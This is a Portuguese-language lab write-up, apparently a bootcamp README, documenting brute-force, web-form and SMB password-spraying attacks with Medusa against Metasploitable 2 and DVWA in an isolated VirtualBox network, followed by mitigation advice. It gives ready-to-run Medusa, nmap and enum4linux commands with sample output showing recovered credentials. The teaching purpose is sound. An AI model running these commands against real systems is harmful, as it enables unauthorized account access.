# Desafio DIO — Ataques de Força Bruta com Kali Linux e Medusa

## 📋 Visão Geral

Este repositório documenta um laboratório prático de pentest com **Kali Linux** e a ferramenta **Medusa**, contra ambientes intencionalmente vulneráveis: **Metasploitable 2** e **DVWA (Damn Vulnerable Web Application)**. O objetivo é demonstrar o funcionamento de ataques de força bruta/dicionário em diferentes serviços (FTP, formulário web, SMB) e propor medidas de mitigação.

> ⚠️ Laboratório isolado: todas as máquinas rodam em rede interna (host-only) no VirtualBox, sem acesso à internet ou a sistemas de terceiros.

## 🧪 Ambiente

| Máquina | Papel | IP (rede host-only) |
|---|---|---|
| Kali Linux | Atacante | 192.168.56.10 |
| Metasploitable 2 | Alvo (FTP, SMB) | 192.168.56.20 |
| DVWA | Alvo (aplicação web) | 192.168.56.20:80 |

**Rede:** adaptador *Host-only* no VirtualBox, isolando o laboratório da rede física e da internet.

### Ferramentas utilizadas

- Kali Linux 2024.x
- Medusa 2.2
- Nmap (reconhecimento de serviços)
- enum4linux (enumeração SMB)
- Burp Suite (opcional, para mapear o formulário do DVWA)

## 🔍 Reconhecimento inicial

```bash
nmap -sV -p21,22,139,445,80 192.168.56.20
```

Saída (exemplo):

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8
139/tcp open  netbios-ssn Samba smbd 3.X
445/tcp open  netbios-ssn Samba smbd 3.X
```

## 📁 Wordlists

Wordlists simples e propositalmente fracas, típicas de ambientes de teste/CTF (ver pasta `wordlists/`).

## 1️⃣ Ataque de força bruta em FTP

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
```

Saída (exemplo):

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
```

**Validação:** login manual via `ftp 192.168.56.20` confirmando a credencial encontrada.

## 2️⃣ Automação de tentativas no formulário web (DVWA)

Com o DVWA configurado em security level *low*, mapeei a requisição POST do login (`/dvwa/login.php`) e os parâmetros `username`, `password`, `Login`, além do cookie de sessão necessário.

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt \
  -M web-form \
  -m FORM:'/dvwa/login.php' \
  -m DENY-SIGNAL:'Login failed' \
  -m FORM-PARAMS:'username=&password=&Login=Login' \
  -t 4
```

> Observação: o módulo `web-form` do Medusa exige ajuste de cookies/token CSRF; em security level *medium/high* do DVWA é preciso capturar o token dinamicamente (script próprio ou Burp Intruder) antes de automatizar.

Saída (exemplo):

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.20 User: admin Password: password [SUCCESS]
```

## 3️⃣ Password spraying em SMB com enumeração de usuários

Enumeração de usuários:

```bash
enum4linux -U 192.168.56.20
```

Password spraying (uma senha comum testada contra vários usuários, evitando bloqueio de conta por excesso de tentativas em um único usuário):

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -p "123456" -M smbnt -t 1
```

Saída (exemplo):

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.20 User: msfadmin Password: 123456 [SUCCESS]
```

## 🛡️ Recomendações de mitigação

| Vetor | Risco identificado | Mitigação |
|---|---|---|
| FTP | Credenciais fracas, serviço desatualizado (vsftpd 2.3.4) | Atualizar o serviço, desabilitar FTP anônimo, usar SFTP/FTPS, política de senha forte |
| Formulário web | Sem limite de tentativas, sem CAPTCHA | Rate limiting, bloqueio progressivo de IP/conta, CAPTCHA, MFA |
| SMB | Enumeração de usuários exposta, senhas fracas/reutilizadas | Desabilitar enumeração anônima, política de bloqueio de conta, segmentação de rede, MFA |
| Geral | Falta de monitoramento | Fail2Ban/IDS, alertas de múltiplas tentativas de login |

## 📚 Aprendizados

- Ataques de força bruta são simples de executar, mas sua eficácia depende diretamente de wordlists fracas e da ausência de controles de limite de tentativas.
- Password spraying é mais furtivo que o brute-force tradicional, pois evita bloqueio de conta por tentativas excessivas em um único usuário.
- Medidas simples (rate limiting, MFA, bloqueio de conta, atualização de serviços) neutralizam a maioria desses ataques.

## 📖 Referências

- [Medusa Documentation](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA](http://www.dvwa.co.uk/)
- [Kali Linux](https://www.kali.org/)
- [Nmap Reference Guide](https://nmap.org/book/)
"# bruteforce-lab-kali-medusa" 
